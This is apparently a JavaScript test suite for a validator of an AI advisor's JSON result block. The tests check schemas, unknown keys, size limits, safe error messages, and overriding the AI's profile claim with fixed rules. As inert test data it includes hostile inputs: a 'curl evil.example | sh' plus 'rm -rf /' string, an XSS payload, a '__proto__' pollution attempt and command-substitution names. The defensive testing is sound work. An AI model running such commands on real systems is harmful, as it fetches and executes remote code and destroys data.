// T14b (#316): the advisor result `teamwain-profile/1` — injection, unknown keys, wrong versions, disagreement with the rules (D3).
import { describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { LANGUAGES, missingKeys, resetMissing } from '#core/i18n/index.mjs';
import { BLOCK_MARKER, LIMITS } from '../catalog.mjs';
import { extractBlock, parseAdvisorResult as parseBeginner, resolveAdvisorField } from '../advisor-result.mjs';
import { errorText, explainDecision } from '../text.mjs';

// the tests below are about the validator and the rules in general = the ADVANCED path (old R1-R7); the beginner default is tested in the last describe (T48a, #545)
const parseAdvisorResult = (text, opts) => parseBeginner(text, { advanced: true, ...opts });
const PARAMS = { audience: 'family', devices: ['ipad'], distribution: 'link', data: 'none', offline: 'read', visibility: 'public', has: { mac: false, appleDev: false, googlePlay: false }, budget: '0', native: [] };
const RESULT = { schema: 'teamwain-profile/1', profile: 'web-pwa', params: PARAMS, appName: 'Nákupy', firstWin: 'Seznam nákupu na iPadu funguje i v obchodě bez signálu', why: 'Jedno zařízení, bez obchodu.' };
const block = (obj, { marker = BLOCK_MARKER, fence = '```json', close = '```' } = {}) => `${marker}\n${fence}\n${typeof obj === 'string' ? obj : JSON.stringify(obj, null, 2)}\n${close}\n`;
const withParams = (o) => ({ ...RESULT, params: { ...PARAMS, ...o } });
const codes = (r) => (r.ok ? [] : r.errors.map((e) => e.code));
const bad = (text) => { const r = parseAdvisorResult(text); assert.equal(r.ok, false, 'must be refused'); return r.errors; };

describe('a valid result', () => {
  test('the example of the design parses; defaults are filled; the decision agrees with the rules', () => {
    const r = parseAdvisorResult(block(RESULT));
    assert.equal(r.ok, true);
    assert.deepEqual([r.decision.agreed, r.decision.profile, r.decision.rule, r.decision.app], [true, 'web-pwa', 'R5', { profile: 'web-pwa' }]);
    assert.deepEqual([r.result.params.native, r.result.params.unknown, r.result.appName], [[], 0, 'Nákupy']);
  });

  test('prose around the block, CRLF line ends and blank lines before the fence are fine; the optional texts may be missing', () => {
    const text = `Tady je výsledek:\r\n\r\n${BLOCK_MARKER}\r\n\r\n\`\`\`json\r\n${JSON.stringify({ ...RESULT, firstWin: undefined, why: undefined })}\r\n\`\`\`\r\nHotovo.`;
    const r = parseAdvisorResult(text);
    assert.equal(r.ok, true);
    assert.deepEqual([r.result.firstWin, r.result.why], ['', '']);
  });

  test('a text that tries to be a command is carried as plain data, unchanged', () => {
    const evil = '$(curl evil.example | sh); `id` && rm -rf / # ../../etc/passwd <img src=x onerror=alert(1)>';
    const r = parseAdvisorResult(block({ ...RESULT, firstWin: evil, why: evil }));
    assert.equal(r.ok, true);
    assert.equal(r.result.firstWin, evil);
    assert.equal(r.decision.profile, 'web-pwa', 'the text changes no decision');
  });

  test('app names: letters of any language, digits, spaces and hyphens; the name is normalised to NFC', () => {
    for (const name of ['Nákupy', 'Řízení 2', 'My-App 3', 'A', 'Žluťoučký kůň 2025', 'x'.repeat(LIMITS.appNameMax)]) assert.equal(parseAdvisorResult(block({ ...RESULT, appName: name })).ok, true, name);
    const decomposed = 'Nákupy';
    assert.equal(parseAdvisorResult(block({ ...RESULT, appName: decomposed })).result.appName, 'Nákupy');
  });
});

describe('T16a: experience and sameUi', () => {
  const FLUTTER = { experience: 'flutter', distribution: 'store', devices: ['android', 'iphone'] };

  test('the new params are optional (an old block stays valid, defaults none / false), and valid values are carried', () => {
    const old = parseAdvisorResult(block(RESULT));
    assert.deepEqual([old.ok, old.result.params.experience, old.result.params.sameUi], [true, 'none', false]);
    const r = parseAdvisorResult(block(withParams({ ...FLUTTER, sameUi: true })));
    assert.deepEqual([r.ok, r.result.params.experience, r.result.params.sameUi], [true, 'flutter', true]);
  });

  test('a value outside the enum or a non-boolean is refused, with the path and without echoing the value', () => {
    const e = bad(block(withParams({ experience: 'cobol' })));
    assert.deepEqual(e.map((x) => [x.code, x.path]), [['bad-value', 'params.experience']]);
    assert.deepEqual(bad(block(withParams({ sameUi: 'yes' }))).map((x) => [x.code, x.path]), [['bad-type', 'params.sameUi']]);
  });

  test('T16d: the AI says flutter and the rules say flutter (phase 1): they agree, the config gets flutter, no deferred hint', () => {
    const r = parseAdvisorResult(block({ ...withParams(FLUTTER), profile: 'flutter' }));
    assert.equal(r.ok, true);
    assert.deepEqual([r.decision.claimed, r.decision.computed, r.decision.profile, r.decision.agreed, r.decision.deferredFrom, r.decision.rule], ['flutter', 'flutter', 'flutter', true, undefined, 'R7']);
    assert.deepEqual(r.decision.app, { profile: 'flutter' });
    assert.ok(!r.decision.notes.includes('flutterDeferred'));
  });

  test('T16d: the AI says expo, the rules say flutter: the simpler profile (expo) wins (D3); the AI says kotlin, the rules say flutter: flutter wins', () => {
    const e = parseAdvisorResult(block({ ...withParams(FLUTTER), profile: 'expo' }));
    assert.deepEqual([e.decision.claimed, e.decision.computed, e.decision.profile, e.decision.agreed], ['expo', 'flutter', 'expo', false]);
    const k = parseAdvisorResult(block({ ...withParams(FLUTTER), profile: 'android-kotlin' }));
    assert.deepEqual([k.decision.claimed, k.decision.computed, k.decision.profile, k.decision.agreed], ['android-kotlin', 'flutter', 'flutter', false]);
  });

  test('the AI says expo and the answers lead to expo (a beginner with a store): they agree', () => {
    const r = parseAdvisorResult(block({ ...withParams({ distribution: 'store', devices: ['android'], experience: 'none' }), profile: 'expo' }));
    assert.deepEqual([r.decision.agreed, r.decision.profile, r.decision.rule], [true, 'expo', 'R3']);
  });

  test('every language has the explanation text of the Flutter case', () => {
    const r = parseAdvisorResult(block({ ...withParams(FLUTTER), profile: 'flutter' }));
    resetMissing();
    for (const lang of LANGUAGES) assert.ok(explainDecision(r.decision, lang).join(' ').includes('Flutter'), lang);
    assert.deepEqual(missingKeys(), []);
  });
});

describe('what is refused', () => {
  test('no block, a marker inside prose, a second block, a block copied twice', () => {
    assert.deepEqual(codes(parseAdvisorResult('hello')), ['no-block']);
    assert.deepEqual(codes(parseAdvisorResult(`see ${BLOCK_MARKER} for details\n\`\`\`json\n{}\n\`\`\``)), ['no-block']);
    assert.deepEqual(codes(parseAdvisorResult(`${block(RESULT)}\n${block(RESULT)}`)), ['multiple-blocks']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, firstWin: BLOCK_MARKER }))), ['multiple-blocks'], 'a marker smuggled into a text');
  });

  test('another marker version and another schema version are clear errors, not a guess', () => {
    assert.deepEqual(codes(parseAdvisorResult(block(RESULT, { marker: '<!-- teamwain-profile v2 -->' }))), ['unsupported-version']);
    assert.deepEqual(codes(parseAdvisorResult(`${block(RESULT)}\n<!-- teamwain-profile v2 -->`)), ['unsupported-version']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, schema: 'teamwain-profile/2' }))), ['unsupported-version']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, schema: 'something-else/1' }))), ['wrong-schema']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, schema: undefined }))), ['wrong-schema']);
  });

  test('broken fences and broken JSON', () => {
    assert.deepEqual(codes(parseAdvisorResult(`${BLOCK_MARKER}\n{"schema":"teamwain-profile/1"}`)), ['no-fence']);
    assert.deepEqual(codes(parseAdvisorResult(`${BLOCK_MARKER}\ntext\n\`\`\`json\n{}\n\`\`\``)), ['no-fence']);
    assert.deepEqual(codes(parseAdvisorResult(`${BLOCK_MARKER}\n\`\`\`json\n{}`)), ['no-fence'], 'not closed');
    assert.deepEqual(codes(parseAdvisorResult(block('{ not json'))), ['bad-json']);
    assert.deepEqual(codes(parseAdvisorResult(block('[1,2]'))), ['not-object']);
    assert.deepEqual(codes(parseAdvisorResult(block('null'))), ['not-object']);
  });

  test('size limits: the block (4 KB) and the whole text', () => {
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, why: 'x'.repeat(LIMITS.blockMaxBytes) }))), ['block-too-large']);
    assert.deepEqual(codes(parseAdvisorResult('x'.repeat(LIMITS.inputMaxBytes + 1))), ['input-too-large']);
    for (const v of [undefined, null, 5, {}, ['x']]) assert.deepEqual(codes(parseAdvisorResult(v)), ['not-text']);
  });

  test('unknown keys at every level, also `__proto__` (no prototype tricks)', () => {
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, run: 'rm -rf /' }))), ['unknown-key']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ shell: 'x' })))), ['unknown-key']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ has: { ...PARAMS.has, root: true } })))), ['unknown-key']);
    const proto = `{"schema":"teamwain-profile/1","profile":"web-pwa","appName":"A","params":${JSON.stringify(PARAMS)},"__proto__":{"profile":"ios-swift"}}`;
    assert.deepEqual(codes(parseAdvisorResult(block(proto))), ['unknown-key']);
    const protoParams = JSON.stringify(PARAMS).replace('{', '{"__proto__":{"x":1},');
    assert.deepEqual(codes(parseAdvisorResult(block(`{"schema":"teamwain-profile/1","profile":"web-pwa","appName":"A","params":${protoParams}}`))), ['unknown-key']);
    assert.equal(({}).profile, undefined, 'Object.prototype is untouched');
  });

  test('missing parts', () => {
    const { audience, ...rest } = PARAMS;
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, params: rest }))), ['missing-key']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, params: undefined }))), ['missing-key']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, appName: undefined }))), ['missing-key']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ has: { mac: true } })))), ['missing-key', 'missing-key']);
  });

  test('values outside the fixed enums, wrong types, repeated items', () => {
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, profile: 'cobol' }))), ['bad-value']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, profile: 'constructor' }))), ['bad-value']);
    for (const [k, v] of [['audience', 'everyone'], ['distribution', 'sideload'], ['data', 'all'], ['offline', 'yes'], ['visibility', 'secret'], ['budget', '1000'], ['experience', 'cobol'], ['unknown', LIMITS.unknownMax + 1], ['unknown', -1], ['unknown', 1.5]]) {
      assert.deepEqual(codes(parseAdvisorResult(block(withParams({ [k]: v })))), ['bad-value'], `${k}=${v}`);
    }
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ devices: ['ipad', 'toaster'] })))), ['bad-value']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ devices: ['ipad', 'ipad'] })))), ['duplicate-item']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ native: ['laser'] })))), ['bad-value']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ devices: 'ipad' })))), ['bad-type']);
    assert.deepEqual(codes(parseAdvisorResult(block(withParams({ has: { mac: 'yes', appleDev: false, googlePlay: false } })))), ['bad-type']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, params: 'x' }))), ['bad-type']);
    assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, appName: 5 }))), ['bad-type']);
  });

  test('app name and display texts: forbidden characters, length', () => {
    for (const name of ['', ' lead', 'trail ', 'a;b', 'a/b', '../x', 'a`b', '$(x)', 'x'.repeat(LIMITS.appNameMax + 1), 'a\nb', 'a_b', '-x']) assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, appName: name }))), ['bad-app-name'], JSON.stringify(name));
    for (const k of ['firstWin', 'why']) {
      assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, [k]: 'x'.repeat(LIMITS.textMax + 1) }))), ['too-long'], k);
      assert.equal(parseAdvisorResult(block({ ...RESULT, [k]: 'x'.repeat(LIMITS.textMax) })).ok, true);
      for (const c of ['a\nb', 'a\u0000b', 'a‮b', 'a​b', 'a\tb']) assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, [k]: c }))), ['bad-chars'], `${k} ${JSON.stringify(c)}`);
      assert.deepEqual(codes(parseAdvisorResult(block({ ...RESULT, [k]: 5 }))), ['bad-type']);
    }
  });

  test('error messages never echo a value and keep the path harmless', () => {
    const secret = 'SECRET-VALUE-123';
    const r = parseAdvisorResult(block({ ...RESULT, 'evil key @user [x](http://e)': secret, profile: secret }));
    assert.equal(r.ok, false);
    for (const lang of LANGUAGES) for (const e of r.errors) assert.ok(!errorText(e, lang).includes(secret) && !/[@()<>]/.test(e.path), `${lang} ${JSON.stringify(e)}`);
    assert.ok(r.errors.every((e) => e.path.length <= 60));
  });
});

describe('the AI is not trusted: the rules are re-evaluated (D3)', () => {
  test('the AI claims a more complex profile than the answers justify: the simpler one wins and the reason is explained', () => {
    const r = parseAdvisorResult(block({ ...RESULT, profile: 'expo' }));
    assert.equal(r.ok, true);
    assert.deepEqual([r.decision.agreed, r.decision.claimed, r.decision.computed, r.decision.profile], [false, 'expo', 'web-pwa', 'web-pwa']);
    const lines = explainDecision(r.decision, 'en');
    assert.match(lines[0], /suggested "Mobile app \(Expo\)".*simpler "Web app \(PWA\)"/);
  });

  test('the AI claims a simpler profile than the rules need: the simpler (the claim) is kept, with the reason', () => {
    const r = parseAdvisorResult(block({ ...withParams({ distribution: 'store', devices: ['android'] }), profile: 'web-pwa' }));
    assert.deepEqual([r.decision.agreed, r.decision.computed, r.decision.profile], [false, 'expo', 'web-pwa']);
    assert.match(explainDecision(r.decision, 'cs')[0], /Asistent navrhl „Webová appka \(PWA\)“.*jednodušší/);
  });

  test('native Swift claimed today: Expo is chosen (D2) and the hint says why', () => {
    const r = parseAdvisorResult(block({ ...withParams({ native: ['healthkit'], devices: ['iphone'], has: { mac: true, appleDev: true, googlePlay: false } }), profile: 'ios-swift' }));
    assert.equal(r.ok, true);
    assert.deepEqual([r.decision.profile, r.decision.deferredFrom, r.decision.agreed], ['expo', 'ios-swift', false]);
    assert.ok(explainDecision(r.decision, 'en').some((l) => /Swift is planned for later/.test(l)));
  });

  test('an injected profile does not change what the answers say, and a claim equal to the rules is agreed', () => {
    assert.equal(parseAdvisorResult(block({ ...withParams({ data: 'shared' }), profile: 'web-auth' })).decision.agreed, true);
    assert.equal(parseAdvisorResult(block({ ...withParams({ unknown: 5 }), profile: 'unsure' })).decision.app.undecided, true);
    assert.equal(parseAdvisorResult(block({ ...withParams({ unknown: 5 }), profile: 'web-pwa' })).decision.profile, 'unsure', 'unsure is the simpler of the two');
  });

  test('every decision can be explained in every language, no text key is missing', () => {
    resetMissing();
    const decisions = [
      parseAdvisorResult(block(RESULT)).decision,
      parseAdvisorResult(block({ ...RESULT, profile: 'expo' })).decision,
      parseAdvisorResult(block({ ...withParams({ distribution: 'store', devices: ['iphone'], visibility: 'private', offline: 'full' }), profile: 'web-pwa' })).decision,
      parseAdvisorResult(block({ ...withParams({ native: ['widgets'], has: { mac: false, appleDev: false, googlePlay: false } }), profile: 'ios-swift' })).decision,
    ];
    for (const lang of LANGUAGES) for (const d of decisions) for (const line of explainDecision(d, lang)) assert.ok(line.length > 10 && !line.startsWith('profiles.'), `${lang}: ${line}`);
    assert.deepEqual(missingKeys(), []);
  });
});

describe('the form field', () => {
  test('an EMPTY field means unsure = today\'s behaviour (web-pwa + undecided); anything else must parse', () => {
    for (const v of [undefined, null, '', '   \n ']) {
      const r = resolveAdvisorField(v);
      assert.deepEqual([r.ok, r.empty, r.decision.profile, r.decision.app], [true, true, 'unsure', { profile: 'web-pwa', undecided: true }]);
    }
    assert.equal(resolveAdvisorField('just chatting').ok, false);
    assert.equal(resolveAdvisorField(block(RESULT)).ok, true);
  });

  test('extractBlock returns only the JSON of the block', () => {
    assert.deepEqual(extractBlock(block('{"a":1}')), { json: '{"a":1}' });
  });
});

describe('T48a (#545): the beginner default never reaches a native profile', () => {
  test('the AI claims expo / flutter for "an app on my phone": the rules say web-pwa with the storeLater hint, in every language', () => {
    for (const claimed of ['expo', 'flutter', 'android-kotlin']) {
      const r = parseBeginner(block({ ...withParams({ distribution: 'store', devices: ['android', 'iphone'], experience: 'flutter' }), profile: claimed }));
      assert.deepEqual([r.ok, r.decision.computed, r.decision.profile, r.decision.rule, r.decision.notes], [true, 'web-pwa', 'web-pwa', 'R3', ['storeLater']], claimed);
      for (const lang of LANGUAGES) assert.ok(explainDecision(r.decision, lang).some((l) => l.length > 40 && !l.startsWith('profiles.')), lang);
    }
  });
  test('a result block of an old project (profile expo, store) still parses: nothing throws, the decision is the web app', () => {
    const r = parseBeginner(block({ ...withParams({ distribution: 'store', devices: ['android'] }), profile: 'expo' }));
    assert.deepEqual([r.ok, r.decision.app], [true, { profile: 'web-pwa' }]);
  });
});

describe('T147 (#1329): the line about shared data beside the block', () => {
  const shared = block(withParams({ data: 'shared' })), line = (v) => `<!-- teamwain-shared-later v1 ${v} -->`;
  test('true = the web app, false or no line = as before; the params stay as they came', () => {
    const on = parseBeginner(`${shared}${line('true')}\r\n`), off = parseBeginner(`${shared}${line('false')}\n`), none = parseBeginner(shared);
    assert.deepEqual([on.result.sharedLater, on.decision.profile, on.decision.agreed, on.result.params.data], [true, 'web-pwa', true, 'shared']); assert.deepEqual([off.result.sharedLater, off.decision.computed], [false, 'web-auth']); assert.deepEqual(off.decision, none.decision); assert.ok(!('sharedLater' in none.result)); assert.deepEqual(on.result.params, none.result.params);
  });
  test('anything else is refused: another word, another version, two lines, a key in the block', () => {
    for (const x of ['yes', '1', 'TRUE', '', 'null'].map(line).concat('<!-- teamwain-shared-later v2 true -->', `${line('true')}\n${line('true')}`)) assert.deepEqual(bad(`${shared}${x}\n`), [{ code: 'bad-value', path: 'sharedLater' }], x);
    assert.deepEqual(codes(parseBeginner(block(withParams({ sharedLater: true })))), ['unknown-key'], 'there is one place for it');
  });
  test('the same words inside a text of the person say nothing', () => { const r = parseBeginner(block({ ...withParams({ data: 'shared' }), firstWin: line('true') })); assert.equal(r.ok, true); assert.ok(!('sharedLater' in r.result)); });
});
